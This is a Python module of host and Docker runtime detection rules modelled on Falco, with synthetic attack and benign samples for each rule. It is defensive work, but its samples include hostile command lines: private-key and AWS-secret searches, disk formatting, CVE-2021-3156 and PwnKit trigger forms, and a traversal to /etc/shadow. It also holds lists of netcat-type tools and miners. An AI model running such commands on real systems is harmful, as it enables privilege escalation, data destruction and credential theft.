"""The rest of the Falco rule set: host rules on auditd events and container rules on Docker collector events.

runtime_rules.py holds the engine and the first rules, and imports this module to add these. Each rule carries the
names of the upstream Falco rules it stands for, and one sample attack and one harmless look-alike that become its
synthetic scenarios (simulate.py). CATALOGUE lists every upstream rule, including those that cannot run and why.

Sample actions:
  ("run", [program path, args...], {uid, auid, tty, ppid})      one program start
  ("write", program, path, {created, auid}) / ("read", program, path) / ("delete", program, path) / ("mkdir", ...)
  ("call", program, syscall number, {a0, paths, ip, port, uid, auid})
  ("docker", kind, container changes, process)
"""

import ipaddress
import re

from . import runtime_rules as rt
from .attack import techniques

_OK = lambda event: event.get("outcome") != "failure"
_DELETES = ("File Deleted", "Directory Deleted", "File Renamed")
_CHANGES = (*rt._WRITES, *_DELETES, "Directory Created")
_BIN_DIRS = ["/bin/", "/sbin/", "/usr/bin/", "/usr/sbin/", "/usr/local/bin/", "/usr/local/sbin/"]
_PACKAGES = ["dpkg", "rpm", "apt", "apt-get", "dnf", "yum"]
_SHELLS = list(rt._SHELLS)


def _when(failed, test):
    """A condition from test(event, params) -> (field, value, meaning) or None."""
    def condition(event, params):
        return test(event, params)
    condition.failed = failed
    return condition


def _op(*operations, allow_failure=False):
    return _when(f"not a {' or '.join(operations)} event", lambda e, p: ("operation", e["operation"], "the activity")
                 if e.get("operation") in operations and (allow_failure or _OK(e)) else None)


def _program(meaning="a listed program"):
    return _when("the program is not in `programs`",
                 lambda e, p: ("exe", e.get("exe") or "?", meaning) if rt.program(e) in p["programs"] else None)


def _command(pattern, meaning):
    regex = re.compile(pattern, re.I)
    return _when(f"the command does not show {meaning}",
                 lambda e, p: ("cmdline", e["cmdline"], meaning) if regex.search(e.get("cmdline") or "") else None)


def _path(pattern=None, meaning="a watched path"):
    regex = re.compile(pattern) if pattern else None
    def test(e, p):
        path = e.get("file_path") or ""
        if rt._under(path, p.get("watch_paths", ())) or (regex and regex.search(path)):
            return "file_path", path, meaning
    return _when("the path is not watched", test)


def _related(meaning="a sensitive file"):
    def test(e, p):
        import json
        try:
            others = json.loads(e.get("related_paths") or "[]")
        except ValueError:
            others = []
        for path in (e.get("file_path"), *others):
            if rt._under(path, p["watch_paths"]):
                return "file_path", path, meaning
    return _when("no sensitive file is involved", test)


def _syscall(*names):
    return _when("another system call", lambda e, p: ("syscall", e["syscall"], "the system call")
                 if e.get("syscall") in names else None)


_PARENT = _when("the parent program is not in `parents`, or its start was not recorded",
                lambda e, p: ("parent_exe", e["parent_exe"], "the parent program")
                if e.get("parent_exe") and rt.program({"exe": e["parent_exe"]}) in p["parents"] else None)
_SESSION = _when("no login session", lambda e, p: ("auid", e["auid"], "a login session")
                 if e.get("auid") not in (None, rt.UNSET) else None)
_TTY = _when("no terminal", lambda e, p: ("tty", e["tty"], "typed at a terminal") if e.get("tty") else None)
_NOT_ROOT = _when("run by root", lambda e, p: ("user", e.get("user") or "?", "not root")
                  if (e.get("user") or "").lower() not in ("root", "uid:0") else None)


def _public(e, p):
    try:
        address = ipaddress.ip_address(e.get("dest_ip") or "")
    except ValueError:
        return None
    if address.is_global:
        return "dest_ip", e["dest_ip"], "a public address"


_PUBLIC = _when("not a public address", _public)
_ADDRESS = _when("no network address (a local socket)", lambda e, p: ("dest_ip", e["dest_ip"], "a network peer")
                 if e.get("dest_ip") and not e["dest_ip"].startswith(("127.", "::1")) else None)
_PORT = _when("the port is not in `ports`", lambda e, p: ("dest_port", e["dest_port"], "a listed port")
              if str(e.get("dest_port")) in p["ports"] else None)


# --- Container conditions ---------------------------------------------------------------------

def _box(event):
    return event.get("container") or {}


def _container(failed, field, meaning):
    """A condition on the container's settings: field(container, params) returns what matched, or a false value."""
    def test(e, p):
        found = field(_box(e), p)
        if found:
            return "container", f"{_box(e).get('name') or '?'}: {found}", meaning
    return _when(failed, test)


_IN_PROCESS = _op("Container Exec", "Container Process")
_STARTED = _op("Container Started")


def _mounted(box, params):
    for mount in box.get("mounts") or []:
        source = (mount.get("source") or "").lower()
        for entry in params["watch_paths"]:
            if source == entry or (entry != "/" and source == entry.rstrip("/")) \
                    or (entry != "/" and entry.endswith("/") and source.startswith(entry)):
                return f"{mount['source']} is mounted at {mount.get('destination')}"


def _capabilities(box, params):
    found = [c for c in box.get("cap_add") or [] if c.lower() in params["capabilities"]]
    return ", ".join(found)


_PRIVILEGED = _container("the container is not privileged", lambda b, p: b.get("privileged") and "privileged",
                         "a privileged container")

# --- Rules ------------------------------------------------------------------------------------

STABLE, INCUBATING, SANDBOX = "falco_rules.yaml", "falco-incubating_rules.yaml", "falco-sandbox_rules.yaml"
RULES = []


def _add(rule_id, name, severity, technique_ids, upstream, description, conditions, attack, benign, params=None,
         needs="execve", operations=None, on=True, collection="host", subject=None):
    ignore = ("ignore_programs", "ignore_commands") if needs in ("execve", "container", "environment", "sensor") \
        else ("ignore_programs",)
    params = {**(params or {})}
    for key in ignore:
        params.setdefault(key, [])
    extra = [rt._not_ignored_program] + ([rt._not_ignored_command] if "ignore_commands" in params else [])
    if operations is None:
        operations = {"execve": ("Process Executed",), "watch": rt._WRITES, "reads": ("File Opened",)}[needs]
    RULES.append({
        "id": rt.PREFIX + rule_id, "name": name, "description": description, "severity": severity,
        "techniques": techniques(*technique_ids), "params": {**params, "ignore_users": [], "window_seconds": 300},
        "falco": "; ".join(upstream), "upstream": upstream, "rationale": description,
        "fields": ("operation", "container", "exe", "cmdline") if collection == "docker" else
                  ("operation", "exe", "cmdline", "file_path", "user"),
        "conditions": [*conditions, *extra], "operations": operations, "needs": needs, "default": on,
        "collection": collection, "subject": subject or (_container_subject if collection == "docker" else
                                                         rt._path if needs in ("watch", "reads") else rt._command),
        "samples": (attack, benign)})


def _container_subject(event):
    name = _box(event).get("name") or "unknown container"
    return name if event.get("operation") == "Container Started" else f"{name}:{event.get('exe') or '?'}"


def _run(*argv, **kw):
    return ("run", list(argv), kw)


_BASH = "/usr/bin/bash"

# ---- Host: programs that are started ----
_add("crypto_miner_stratum", "Crypto mining protocol on a command line", "critical", ["T1496"],
     ["Detect crypto miners using the Stratum protocol"],
     "A command names a Stratum mining pool address, which only mining software uses.",
     [_op("Process Executed"), _command(r"stratum2?\+(?:tcp|ssl|udp)://", "a mining pool address")],
     [_run("/tmp/x/m", "-o", "stratum+tcp://pool.example:3333")], [_run("/usr/bin/curl", "https://example.com/stratum")])
_add("crypto_miner_process", "Known crypto miner started", "critical", ["T1496"], ["Known Cryptominer Process Executed"],
     "A program with the name of a known crypto miner was started.",
     [_op("Process Executed"), _program("a known miner")],
     [_run("/tmp/xmrig", "--donate-level=1")], [_run("/usr/bin/xargs", "echo")],
     {"programs": ["xmrig", "xmr-stak", "minerd", "cpuminer", "ccminer", "cgminer", "bfgminer", "nbminer",
                   "ethminer", "nanominer", "lolminer", "t-rex", "kinsing", "kdevtmpfsi"]})
_SEARCHERS = ["grep", "egrep", "fgrep", "rg", "find"]
_add("search_secrets", "Search for private keys", "high", ["T1552.004"], ["Search Private Keys or Passwords"],
     "A search tool was told to look for private keys.",
     [_op("Process Executed"), _program("a search tool"),
      _command(r"private key|id_rsa|id_dsa|id_ecdsa|id_ed25519", "a search for private keys")],
     [_run("/usr/bin/grep", "-r", "BEGIN RSA PRIVATE KEY", "/home")],
     [_run("/usr/bin/grep", "-r", "error", "/var/log")], {"programs": _SEARCHERS})
_add("find_aws_credentials", "Search for AWS credentials", "high", ["T1552.001"], ["Find AWS Credentials"],
     "A search tool was told to look for AWS keys.",
     [_op("Process Executed"), _program("a search tool"),
      _command(r"aws_access_key_id|aws_secret_access_key|\.aws/credentials", "a search for AWS keys")],
     [_run("/usr/bin/grep", "-r", "aws_secret_access_key", "/home")],
     [_run("/usr/bin/grep", "-r", "aws-region", "/etc")], {"programs": _SEARCHERS})


def _wipes(e, p):
    name, command = rt.program(e), e.get("cmdline") or ""
    if name.startswith("mkfs") or name in p["programs"] or (name == "dd" and re.search(r"of=/dev/(?:sd|nvme|vd|xvd)", command)):
        return "cmdline", command or name, "data is destroyed"


_add("bulk_data_removal", "Bulk data removal", "high", ["T1485"], ["Remove Bulk Data from Disk"],
     "A disk is formatted or overwritten, or files are shredded.",
     [_op("Process Executed"), _when("not a wiping command", _wipes)],
     [_run("/usr/sbin/mkfs.ext4", "/dev/sdb1")], [_run("/usr/bin/dd", "if=/dev/zero", "of=/tmp/test.img")],
     {"programs": ["shred", "wipefs", "wipe", "blkdiscard"]})
_add("network_tool", "Network tool started", "medium", ["T1046"], ["Launch Suspicious Network Tool on Host"],
     "A scanning, capture or netcat tool was started. Off by default: administrators use these.",
     [_op("Process Executed"), _program("a network tool")],
     [_run("/usr/bin/nmap", "-sS", "10.0.0.0/24")], [_run("/usr/bin/ping", "-c1", "10.0.0.1")],
     {"programs": ["nc", "ncat", "netcat", "nc.traditional", "nc.openbsd", "socat", "nmap", "tcpdump", "masscan",
                   "tshark"]}, on=False)
_add("sudo_argument_escalation", "sudo exploit arguments (CVE-2021-3156)", "critical", ["T1068"],
     ["Sudo Potential Privilege Escalation"],
     "sudo or sudoedit run with -s or -i and an argument ending in a backslash, the form of the Baron Samedit flaw.",
     [_op("Process Executed"), _SESSION, _program("sudo"),
      _command(r"(?:^| )-[si] (?:.* )?[^ ]*\\(?:\"|'| |$)", "the exploit's argument form")],
     [_run("/usr/bin/sudoedit", "-s", "\\", auid=1000, uid=1000)], [_run("/usr/bin/sudo", "-s", auid=1000, uid=1000)],
     {"programs": ["sudo", "sudoedit"]})
_add("polkit_pkexec", "pkexec run with no arguments (CVE-2021-4034)", "critical", ["T1068"],
     ["Polkit Local Privilege Escalation Vulnerability (CVE-2021-4034)"],
     "pkexec started with an empty argument list, as the PwnKit exploit does.",
     [_op("Process Executed"), _SESSION, _program("pkexec"),
      _when("pkexec was given arguments", lambda e, p: ("cmdline", "(empty)", "no arguments")
            if not "".join(rt._args(e)[1:]) else None)],
     [("run", ["/usr/bin/pkexec", ""], {"auid": 1000, "uid": 1000})],
     [_run("/usr/bin/pkexec", "id", auid=1000, uid=1000)], {"programs": ["pkexec"]})
_add("memfd_execution", "Program run from memory", "high", ["T1620"], ["Fileless execution via memfd_create"],
     "A program ran from an anonymous memory file, so nothing is left on disk.",
     [_op("Process Executed"), _when("not run from memory", lambda e, p: ("exe", e["exe"], "run from memory")
                                     if "memfd:" in (e.get("exe") or "") else None)],
     [_run("/memfd:payload (deleted)", "payload")], [_run("/usr/bin/true", "true")])
_add("db_spawned_process", "Database started a program", "high", ["T1059"], ["DB program spawned process"],
     "A database server started a program that is not part of it. Needs the server's own start to be recorded.",
     [_op("Process Executed"), _PARENT,
      _when("a database program", lambda e, p: ("exe", e.get("exe") or "?", "not a database program")
            if rt.program(e) not in p["parents"] else None)],
     [_run("/usr/lib/postgresql/18/bin/postgres", "postgres"), _run("/usr/bin/curl", "http://x", ppid=4100)],
     [_run("/usr/lib/postgresql/18/bin/postgres", "postgres"),
      _run("/usr/lib/postgresql/18/bin/postgres", "postgres: writer", ppid=4100)],
     {"parents": ["postgres", "mysqld", "mariadbd", "mongod", "redis-server", "sqlservr"]})
_add("web_server_shell", "Web server started a shell", "high", ["T1505.003", "T1059.004"], ["Web Server Spawned Shell"],
     "A web or application server started a shell. Needs the server's own start to be recorded.",
     [_op("Process Executed"), _program("a shell"), _PARENT],
     [_run("/usr/sbin/nginx", "nginx"), _run("/usr/bin/dash", "sh", "-c", "id", ppid=4100)],
     [_run("/usr/bin/bash", "bash"), _run("/usr/bin/dash", "sh", "-c", "id", ppid=4100)],
     {"programs": _SHELLS, "parents": ["nginx", "apache", "apache2", "httpd", "lighttpd", "php-fpm", "caddy",
                                       "node", "tomcat", "java"]})
_add("interactive_recon", "Reconnaissance commands at a terminal", "info", ["T1082"],
     ["Basic Interactive Reconnaissance"],
     "Commands that describe the system, typed at a terminal. Off by default: everyone who administers runs them.",
     [_op("Process Executed"), _program("a reconnaissance command"), _TTY],
     [_run("/usr/bin/whoami", "whoami", tty="pts0", auid=1000)], [_run("/usr/bin/whoami", "whoami")],
     {"programs": ["whoami", "id", "uname", "hostname", "ifconfig", "netstat", "ss", "ps", "last", "w", "who"]},
     on=False)

# ---- Host: files that are written ----
_DOTFILES = r"^(?:/root|/home/[^/]+)/\.(?:bashrc|bash_profile|bash_login|profile|zshrc|zprofile)$"
_WROTE = [rt._wrote]
_add("shell_config_change", "Shell start-up file changed", "medium", ["T1546.004"], ["Modify Shell Configuration File"],
     "A file that runs at every shell login was written.", [*_WROTE, _path(_DOTFILES, "a shell start-up file")],
     [("write", "/usr/bin/tee", "/home/deploy/.bashrc", {})], [("write", "/usr/bin/tee", "/home/deploy/notes.txt", {})],
     {"watch_paths": ["/etc/profile", "/etc/profile.d/", "/etc/bash.bashrc", "/etc/environment"],
      "ignore_programs": [*_PACKAGES, "bash", "zsh"]}, needs="watch")
_add("python_startup_change", "Python start-up file changed", "medium", ["T1546"], ["Modify Python Startup Hook File"],
     "A .pth or sitecustomize file was written; Python runs it at every start.",
     [*_WROTE, _path(r"(?:\.pth|/(?:site|user)customize\.py)$", "a Python start-up file")],
     [("write", "/usr/bin/tee", "/usr/lib/python3/dist-packages/evil.pth", {})],
     [("write", "/usr/bin/tee", "/usr/lib/python3/dist-packages/mod.py", {})],
     {"ignore_programs": [*_PACKAGES, "pip", "pip3"]}, needs="watch")
_add("dev_file_created", "File created under /dev", "medium", ["T1036"], ["Create files below dev"],
     "An ordinary file was created in the device folder, a place to hide. Off by default.",
     [_op("File Created"), _path()], [("write", "/usr/bin/tee", "/dev/.hidden", {})],
     [("write", "/usr/bin/tee", "/tmp/a", {})], {"watch_paths": ["/dev/"], "ignore_programs": ["udevd", "systemd-udevd",
     "systemd", "dockerd", "containerd", "runc"]}, needs="watch", operations=("File Created",), on=False)
_add("binary_dir_write", "Program folder written", "high", ["T1554"], ["Write below binary dir"],
     "A file in a system program folder was written by something other than the package manager.",
     [*_WROTE, _path()], [("write", "/usr/bin/tee", "/usr/bin/ls", {})], [("write", "/usr/bin/dpkg", "/usr/bin/ls", {})],
     {"watch_paths": list(_BIN_DIRS), "ignore_programs": list(_PACKAGES)}, needs="watch")
_add("system_dir_write", "Boot or library folder written", "high", ["T1554"], ["Write below monitored dir"],
     "A file under /boot or the system libraries was written outside a package upgrade.",
     [*_WROTE, _path()], [("write", "/usr/bin/tee", "/boot/initrd.img", {})],
     [("write", "/usr/bin/dpkg", "/boot/initrd.img", {})],
     {"watch_paths": ["/boot/", "/usr/lib/modules/", "/usr/lib/x86_64-linux-gnu/"],
      "ignore_programs": [*_PACKAGES, "update-initramfs", "mkinitramfs", "depmod", "ldconfig", "grub-mkconfig"]},
     needs="watch")
_add("root_dir_write", "File written in / or /root", "medium", ["T1036"], ["Write below root"],
     "A file was written directly in / or /root. Off by default: people keep files there.",
     [*_WROTE, _path(r"^/(?:root/)?[^/]+$", "a file in / or /root")], [("write", "/usr/bin/tee", "/root/x.sh", {})],
     [("write", "/usr/bin/tee", "/root/project/x.sh", {})], {"ignore_programs": list(_PACKAGES)}, needs="watch",
     on=False)
_add("rpm_db_write", "RPM database written", "medium", ["T1036"], ["Write below rpm database"],
     "The RPM database was written by something other than the package manager. Only for RPM systems.",
     [*_WROTE, _path()], [("write", "/usr/bin/tee", "/var/lib/rpm/Packages", {})],
     [("write", "/usr/bin/rpm", "/var/lib/rpm/Packages", {})],
     {"watch_paths": ["/var/lib/rpm/"], "ignore_programs": list(_PACKAGES)}, needs="watch", on=False)
_add("package_repo_change", "Package sources changed", "high", ["T1195"], ["Update Package Repository"],
     "The list of package sources or their signing keys was written.",
     [*_WROTE, _path()], [("write", "/usr/bin/tee", "/etc/apt/sources.list.d/x.list", {})],
     [("write", "/usr/bin/dpkg", "/etc/apt/sources.list.d/x.list", {})],
     {"watch_paths": ["/etc/apt/sources.list", "/etc/apt/sources.list.d/", "/etc/apt/trusted.gpg.d/",
                      "/etc/yum.repos.d/"], "ignore_programs": list(_PACKAGES)}, needs="watch")
_add("binary_dir_tamper", "Program removed or renamed", "high", ["T1554"], ["Modify binary dirs"],
     "A file in a system program folder was deleted or renamed outside the package manager.",
     [_op(*_DELETES), _path()], [("delete", "/usr/bin/rm", "/usr/bin/ps")], [("delete", "/usr/bin/dpkg", "/usr/bin/ps")],
     {"watch_paths": list(_BIN_DIRS), "ignore_programs": list(_PACKAGES)}, needs="watch", operations=_DELETES)
_add("binary_dir_mkdir", "Folder created among programs", "medium", ["T1564.001"], ["Mkdir binary dirs"],
     "A folder was created inside a system program folder.",
     [_op("Directory Created"), _path()], [("mkdir", "/usr/bin/mkdir", "/usr/bin/.x")],
     [("mkdir", "/usr/bin/mkdir", "/tmp/x")],
     {"watch_paths": list(_BIN_DIRS), "ignore_programs": list(_PACKAGES)}, needs="watch",
     operations=("Directory Created",))
_add("hidden_file", "Hidden file or folder created", "info", ["T1564.001"], ["Create Hidden Files or Directories"],
     "A name starting with a dot was created in a watched folder. Off by default: many programs do this.",
     [_op("File Created", "Directory Created"), _path(),
      _when("not a hidden name", lambda e, p: ("file_path", e["file_path"], "a hidden name")
            if (e.get("file_path") or "").rstrip("/").rsplit("/", 1)[-1].startswith(".") else None)],
     [("write", "/usr/bin/tee", "/tmp/.hidden", {})], [("write", "/usr/bin/tee", "/tmp/shown", {})],
     {"watch_paths": ["/tmp/", "/var/tmp/", "/dev/shm/", "/etc/", *_BIN_DIRS]}, needs="watch",
     operations=("File Created", "Directory Created"), on=False)

# ---- Host: files that are read (needs read watches) ----
_SECRETS = ["/etc/shadow", "/etc/gshadow", "/etc/sudoers", "/root/.ssh/id_rsa", "/root/.ssh/id_ed25519",
            "/root/.aws/credentials"]
_KEYFILES = r"^/home/[^/]+/(?:\.ssh/id_[a-z0-9]+|\.aws/credentials)$"
_READ = _op("File Opened")
_SYSTEM_READERS = ["sshd", "sshd-session", "unix_chkpwd", "sudo", "su", "login", "passwd", "chage", "useradd",
                   "usermod", "groupadd", "cron", "systemd", "lightdm", "polkitd", "auditd", "dpkg", "rpm", "ssh",
                   "ssh-add", "ssh-agent"]
_add("read_sensitive_untrusted", "Secret file read by an unusual program", "high", ["T1003.008"],
     ["Read sensitive file untrusted"], "A password, sudoers or key file was read by a program that does not "
     "normally. Off by default until your normal readers are listed.",
     [_READ, _path(_KEYFILES, "a secret file")], [("read", "/usr/bin/cat", "/etc/shadow")],
     [("read", "/usr/sbin/sshd", "/etc/shadow")],
     {"watch_paths": list(_SECRETS), "ignore_programs": list(_SYSTEM_READERS)}, needs="reads", on=False)
_add("read_sensitive_server", "Secret file read by a server program", "critical", ["T1003.008"],
     ["Read sensitive file trusted after startup"], "A web or database server read a password or key file.",
     [_READ, _program("a server program"), _path(_KEYFILES, "a secret file")],
     [("read", "/usr/sbin/nginx", "/etc/shadow")], [("read", "/usr/sbin/nginx", "/etc/nginx/nginx.conf")],
     {"watch_paths": list(_SECRETS),
      "programs": ["nginx", "apache", "apache2", "httpd", "postgres", "mysqld", "php-fpm", "node"]}, needs="reads")
_add("read_ssh_info", "SSH folder read by an unusual program", "medium", ["T1552.004"], ["Read ssh information"],
     "A program other than SSH read a user's SSH folder. Off by default.",
     [_READ, _path(r"^/home/[^/]+/\.ssh(?:/|$)", "an SSH folder")], [("read", "/usr/bin/cat", "/root/.ssh/config")],
     [("read", "/usr/bin/ssh", "/root/.ssh/config")],
     {"watch_paths": ["/root/.ssh/"], "ignore_programs": ["ssh", "sshd", "sshd-session", "scp", "sftp",
      "ssh-add", "ssh-agent", "ssh-keygen", "git"]}, needs="reads", on=False)
_add("read_shell_config", "Shell start-up file read by an unusual program", "info", ["T1546.004"],
     ["Read Shell Configuration File"], "A program that is not a shell read a shell start-up file. Off by default.",
     [_READ, _path(_DOTFILES, "a shell start-up file")], [("read", "/usr/bin/cat", "/home/deploy/.bashrc")],
     [("read", "/usr/bin/bash", "/home/deploy/.bashrc")], {"ignore_programs": list(_SHELLS)}, needs="reads", on=False)
_add("directory_traversal_read", "Path traversal to a sensitive file", "high", ["T1083"],
     ["Directory traversal monitored file read"],
     "A command reaches a sensitive file through ../../ steps. Read from the command line, not from the file open.",
     [_op("Process Executed"), _command(r"(?:\.\./){2,}[^ \"']*(?:etc/(?:passwd|shadow)|\.ssh/|id_rsa)",
                                        "a traversal to a sensitive file")],
     [_run("/usr/bin/cat", "../../../../etc/shadow")], [_run("/usr/bin/cat", "../../README.md")])
_add("backdoored_liblzma", "sshd loaded a backdoored liblzma (CVE-2024-3094)", "critical", ["T1195"],
     ["Backdoored library loaded into SSHD (CVE-2024-3094)"], "sshd opened liblzma 5.6.0 or 5.6.1.",
     [_READ, _program("sshd"), _path(r"liblzma\.so\.5\.6\.[01]$", "a backdoored library")],
     [("read", "/usr/sbin/sshd", "/usr/lib/x86_64-linux-gnu/liblzma.so.5.6.1")],
     [("read", "/usr/sbin/sshd", "/usr/lib/x86_64-linux-gnu/liblzma.so.5.4.1")],
     {"programs": ["sshd", "sshd-session"]}, needs="reads")

# ---- Host: system calls (needs syscall rules) ----
_TARGETS = ["/etc/passwd", "/etc/shadow", "/etc/sudoers", "/etc/sudoers.d/", "/etc/ssh/", "/root/.ssh/", "/etc/pam.d/"]


def _sys(rule_id, name, severity, technique_ids, upstream, description, operation, conditions, attack, benign,
         params=None, on=True):
    _add(rule_id, name, severity, technique_ids, [upstream], description, [_op(operation), *conditions], attack,
         benign, params, needs="syscall", operations=(operation,), on=on)


def _call(exe, number, **kw):
    return ("call", exe, number, kw)


_sys("ptrace_attach", "Process attached to another", "high", ["T1055"], "PTRACE attached to process",
     "A program attached to another process or wrote its memory.", "Process Attached", [],
     [_call("/tmp/inject", 101, a0=16)], [_call("/usr/bin/gdb", 101, a0=16)],
     {"ignore_programs": ["gdb", "strace", "ltrace", "lldb"]})
_sys("ptrace_antidebug", "Process asked to be traced", "info", ["T1055"], "PTRACE anti-debug attempt",
     "PTRACE_TRACEME, a trick against debuggers. Off by default: strace does it too.", "Trace Me Requested", [],
     [_call("/tmp/mal", 101, a0=0)], [_call("/usr/bin/strace", 101, a0=0)], {"ignore_programs": ["strace", "gdb"]},
     on=False)
_sys("namespace_change", "Process changed namespace", "medium", ["T1611"], "Change thread namespace",
     "A program moved into or created a namespace. Off by default: container tools do this all the time.",
     "Namespace Changed", [], [_call("/tmp/esc", 308)], [_call("/usr/sbin/runc", 308)],
     {"ignore_programs": ["runc", "dockerd", "containerd", "containerd-shim-runc-v", "systemd", "snapd",
                          "snap-confine", "systemd-udevd"]}, on=False)
_sys("setuid_nonroot", "User changed without sudo", "medium", ["T1548.001"], "Non sudo setuid",
     "A non-root session changed its user through a program that is not a known one. Off by default.",
     "User Changed", [_SESSION, _NOT_ROOT], [_call("/tmp/a.out", 105, uid=1000, auid=1000)],
     [_call("/usr/bin/sudo", 105, uid=1000, auid=1000)],
     {"ignore_programs": ["sudo", "su", "pkexec", "newgrp", "sshd", "cron", "login", "systemd", "dbus-daemon"]},
     on=False)
_sys("setuid_bit", "Setuid or setgid bit set", "high", ["T1548.001"], "Set Setuid or Setgid bit",
     "A file was given the bit that makes it run as its owner.", "Setuid Bit Set", [],
     [_call("/usr/bin/chmod", 90, a1=0o4755, paths=[("NORMAL", "/tmp/sh")])],
     [_call("/usr/bin/dpkg", 90, a1=0o4755, paths=[("NORMAL", "/usr/bin/su")])], {"ignore_programs": list(_PACKAGES)})
for _id, _title, _name, _number in (("symlink_sensitive", "Symlink made to a sensitive file",
                                     "Create Symlink Over Sensitive Files", 88),
                                    ("hardlink_sensitive", "Hard link made to a sensitive file",
                                     "Create Hardlink Over Sensitive Files", 86)):
    _names_ = ("symlink", "symlinkat") if _number == 88 else ("link", "linkat")
    _sys(_id, _title, "high", ["T1003.008"], _name, "A link to a sensitive file gets round checks on its path.",
         "Link Created", [_syscall(*_names_), _related()],
         [_call("/usr/bin/ln", _number, paths=[("UNKNOWN", "/etc/shadow"), ("CREATE", "/tmp/s")])],
         [_call("/usr/bin/ln", _number, paths=[("UNKNOWN", "/etc/hosts"), ("CREATE", "/tmp/s")])],
         {"watch_paths": list(_TARGETS), "ignore_programs": list(_PACKAGES)})
_sys("bpf_load", "Kernel program loaded", "high", ["T1547.006"], "BPF Program Not Profiled",
     "A BPF program was loaded into the kernel by a program not known to do it.", "Kernel Program Loaded", [],
     [_call("/tmp/rk", 321, a0=5)], [_call("/usr/lib/systemd/systemd", 321, a0=5)],
     {"ignore_programs": ["systemd", "runc", "dockerd", "containerd", "bpftool", "snapd", "iptables", "nft"]})
_sys("userfaultfd", "userfaultfd used by a non-root user", "medium", ["T1068"],
     "Unprivileged Delegation of Page Faults Handling to a Userspace Process",
     "userfaultfd is a common part of kernel exploits.", "Userfaultfd Opened", [_NOT_ROOT],
     [_call("/tmp/x", 323, uid=1000, auid=1000)], [_call("/usr/bin/qemu", 323)])

# ---- Host: network connections (needs connect rules) ----
_INTERPRETERS = ["python", "perl", "ruby", "php", "node", "lua"]
_COREUTILS = [*_SHELLS, "cat", "ls", "cp", "mv", "echo", "sed", "awk", "grep", "find", "xargs", "base", "mkfifo"]


def _net(rule_id, name, severity, technique_ids, upstream, description, operation, conditions, attack, benign,
         params=None, on=True):
    _add(rule_id, name, severity, technique_ids, [upstream], description,
         [_op(operation, allow_failure=True), *conditions], attack, benign, params, needs="network",
         operations=(operation,), on=on)


def _connect(exe, ip, port, number=42):
    return _call(exe, number, ip=ip, port=port)


_net("miner_pool_port", "Connection to a mining pool port", "high", ["T1496"],
     "Detect outbound connections to common miner pool ports", "A program connected out to a usual mining port.",
     "Network Connect", [_PUBLIC, _PORT], [_connect("/tmp/m", "45.9.20.1", 3333)],
     [_connect("/usr/bin/curl", "45.9.20.1", 443)], {"ports": ["3333", "5555", "7777", "14433", "14444", "45700"]})
_net("interpreter_outbound", "Interpreter connected out", "medium", ["T1071"],
     "Interpreted procs outbound network activity",
     "A script interpreter connected to a public address. Off by default: applications do this.", "Network Connect",
     [_program("an interpreter"), _PUBLIC], [_connect("/usr/bin/python3", "45.9.20.1", 443)],
     [_connect("/usr/bin/curl", "45.9.20.1", 443)], {"programs": list(_INTERPRETERS)}, on=False)
_net("system_program_network", "Shell or system tool used the network", "high", ["T1071"],
     "System procs network activity", "A shell or a basic tool opened a network connection itself.",
     "Network Connect", [_program("a shell or system tool"), _ADDRESS], [_connect(_BASH, "45.9.20.1", 4444)],
     [_connect("/usr/bin/curl", "45.9.20.1", 443)], {"programs": list(_COREUTILS)})
_net("ssh_nonstandard_port", "SSH to an unusual port", "medium", ["T1571"],
     "Disallowed SSH Connection Non Standard Port", "ssh connected out on a port that is not 22.", "Network Connect",
     [_program("ssh"), _PUBLIC, _when("a usual port", lambda e, p: ("dest_port", e.get("dest_port"), "an unusual port")
                                      if str(e.get("dest_port")) not in p["ports"] else None)],
     [_connect("/usr/bin/ssh", "45.9.20.1", 4422)], [_connect("/usr/bin/ssh", "45.9.20.1", 22)],
     {"programs": ["ssh"], "ports": ["22", "53"]})
_net("unexpected_inbound", "Connection accepted from a public address", "medium", ["T1133"],
     "Unexpected inbound connection source",
     "A program accepted a connection from the internet. Off by default: list your public services first.",
     "Network Accept", [_PUBLIC], [_connect("/tmp/bd", "45.9.20.1", 51000, 43)],
     [_connect("/usr/sbin/nginx", "10.0.0.9", 51000, 43)], {"ignore_programs": []}, on=False)
_net("interpreter_inbound", "Interpreter accepted a connection", "medium", ["T1071"],
     "Interpreted procs inbound network activity",
     "A script interpreter accepted a network connection. Off by default.", "Network Accept",
     [_program("an interpreter"), _ADDRESS], [_connect("/usr/bin/python3", "45.9.20.1", 51000, 43)],
     [_connect("/usr/sbin/nginx", "10.0.0.9", 51000, 43)], {"programs": list(_INTERPRETERS)}, on=False)


# ---- Docker: how a container is set up ----
def _docker(rule_id, name, severity, technique_ids, upstream, description, conditions, attack, benign, params=None,
            on=True):
    started = conditions and conditions[0] is _STARTED
    _add(rule_id, name, severity, technique_ids, upstream, description, conditions, [attack], [benign], params,
         needs="container", operations=("Container Started",) if started else ("Container Exec", "Container Process"),
         on=on, collection="docker")


def _started(**box):
    return ("docker", "container_start", box, None)


def _exec(*argv, box=None, **process):
    return ("docker", "exec", box or {}, {"exe": argv[0], "cmdline": " ".join(
        f'"{a}"' if " " in a else a for a in argv), **process})


_docker("privileged_container", "Privileged container started", "critical", ["T1611", "T1610"],
        ["Launch Privileged Container"], "A privileged container can take over the host.", [_STARTED, _PRIVILEGED],
        _started(privileged=True), _started())
_docker("capable_container", "Container given powerful capabilities", "high", ["T1611"],
        ["Launch Excessively Capable Container"], "A container was started with capabilities that reach the host.",
        [_STARTED, _container("no capability in `capabilities`", _capabilities, "a powerful capability")],
        _started(cap_add=["SYS_ADMIN"]), _started(cap_add=["NET_BIND_SERVICE"]),
        {"capabilities": ["all", "sys_admin", "sys_ptrace", "sys_module", "sys_rawio", "dac_read_search", "bpf",
                          "net_admin"]})
_docker("sensitive_mount", "Sensitive host folder mounted in a container", "high", ["T1611"],
        ["Launch Sensitive Mount Container"], "A host folder or the Docker socket is mounted into a container.",
        [_STARTED, _container("no mounted path in `watch_paths`", _mounted, "a sensitive mount")],
        _started(mounts=[{"source": "/var/run/docker.sock", "destination": "/var/run/docker.sock"}]),
        _started(mounts=[{"source": "/srv/app", "destination": "/app"}]),
        {"watch_paths": ["/", "/etc/", "/proc/", "/root/", "/boot/", "/home/", "/var/run/docker.sock",
                         "/run/docker.sock", "/var/lib/docker/"]})
_docker("disallowed_image", "Container from an image not on your list", "medium", ["T1610"],
        ["Launch Disallowed Container"], "Off by default: add your images to `allowed_images` first.",
        [_STARTED, _container("the image is allowed", lambda b, p: b.get("image", "").lower()
                              not in p["allowed_images"] and b.get("image"), "an image that is not allowed")],
